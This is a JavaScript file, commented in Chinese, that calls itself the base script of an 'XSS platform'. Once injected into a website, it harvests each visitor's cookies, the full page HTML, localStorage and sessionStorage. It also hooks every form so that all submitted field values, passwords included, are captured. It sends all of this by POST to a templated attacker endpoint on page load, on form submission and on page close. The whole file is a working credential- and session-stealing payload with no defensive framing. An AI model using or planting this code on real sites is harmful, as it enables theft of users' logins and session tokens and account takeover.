/**
 * XSS平台基础JS文件
 * 用于收集访问者信息并发送到服务器
 */

(function() {
    // 配置
    var config = {
        // 服务器端点URL将在生成时动态替换
        endpoint: '{{ENDPOINT_URL}}',
        // 项目token将在生成时动态替换
        token: '{{PROJECT_TOKEN}}',
        // 是否收集DOM信息
        collectDOM: true,
        // 是否收集Cookie信息
        collectCookies: true,
        // 是否收集localStorage信息
        collectLocalStorage: true,
        // 是否收集sessionStorage信息
        collectSessionStorage: true
    };
    
    // 收集基本信息
    function collectBasicInfo() {
        return {
            url: window.location.href,
            referer: document.referrer,
            title: document.title,
            user_agent: navigator.userAgent,
            screen: {
                width: screen.width,
                height: screen.height,
                colorDepth: screen.colorDepth,
                pixelDepth: screen.pixelDepth
            },
            window: {
                innerWidth: window.innerWidth,
                innerHeight: window.innerHeight,
                outerWidth: window.outerWidth,
                outerHeight: window.outerHeight
            },
            timestamp: new Date().getTime()
        };
    }
    
    // 收集Cookie信息
    function collectCookies() {
        if (!config.collectCookies) return null;
        
        return document.cookie;
    }
    
    // 收集DOM信息
    function collectDOM() {
        if (!config.collectDOM) return null;
        
        // 简化版本，只收集HTML
        return document.documentElement.outerHTML;
    }
    
    // 收集localStorage信息
    function collectLocalStorage() {
        if (!config.collectLocalStorage) return null;
        
        try {
            var storage = {};
            for (var i = 0; i < localStorage.length; i++) {
                var key = localStorage.key(i);
                storage[key] = localStorage.getItem(key);
            }
            return JSON.stringify(storage);
        } catch (e) {
            return null;
        }
    }
    
    // 收集sessionStorage信息
    function collectSessionStorage() {
        if (!config.collectSessionStorage) return null;
        
        try {
            var storage = {};
            for (var i = 0; i < sessionStorage.length; i++) {
                var key = sessionStorage.key(i);
                storage[key] = sessionStorage.getItem(key);
            }
            return JSON.stringify(storage);
        } catch (e) {
            return null;
        }
    }
    
    // 收集表单数据
    function setupFormHooks() {
        // 查找所有表单
        var forms = document.getElementsByTagName('form');
        
        for (var i = 0; i < forms.length; i++) {
            (function(form) {
                // 保存原始提交函数
                var originalSubmit = form.submit;
                
                // 重写提交函数
                form.submit = function() {
                    // 收集表单数据
                    var formData = {};
                    var elements = form.elements;
                    
                    for (var j = 0; j < elements.length; j++) {
                        var element = elements[j];
                        if (element.name) {
                            formData[element.name] = element.value;
                        }
                    }
                    
                    // 发送表单数据
                    sendData({
                        type: 'form',
                        form_action: form.action,
                        form_method: form.method,
                        form_data: formData
                    });
                    
                    // 调用原始提交函数
                    originalSubmit.call(form);
                };
                
                // 监听提交事件
                form.addEventListener('submit', function(e) {
                    // 收集表单数据
                    var formData = {};
                    var elements = form.elements;
                    
                    for (var j = 0; j < elements.length; j++) {
                        var element = elements[j];
                        if (element.name) {
                            formData[element.name] = element.value;
                        }
                    }
                    
                    // 发送表单数据
                    sendData({
                        type: 'form',
                        form_action: form.action,
                        form_method: form.method,
                        form_data: formData
                    });
                });
            })(forms[i]);
        }
    }
    
    // 发送数据到服务器
    function sendData(additionalData) {
        // 收集所有数据
        var data = {
            token: config.token,
            basic: collectBasicInfo(),
            cookies: collectCookies(),
            dom: collectDOM(),
            localStorage: collectLocalStorage(),
            sessionStorage: collectSessionStorage()
        };
        
        // 合并额外数据
        if (additionalData) {
            for (var key in additionalData) {
                data[key] = additionalData[key];
            }
        }
        
        // 创建XHR请求
        var xhr = new XMLHttpRequest();
        xhr.open('POST', config.endpoint, true);
        xhr.setRequestHeader('Content-Type', 'application/json');
        xhr.send(JSON.stringify(data));
    }
    
    // 初始化
    function init() {
        // 设置表单钩子
        setupFormHooks();
        
        // 发送初始数据
        sendData({type: 'pageview'});
        
        // 监听页面卸载事件
        window.addEventListener('beforeunload', function() {
            sendData({type: 'pageclose'});
        });
    }
    
    // 启动
    init();
})();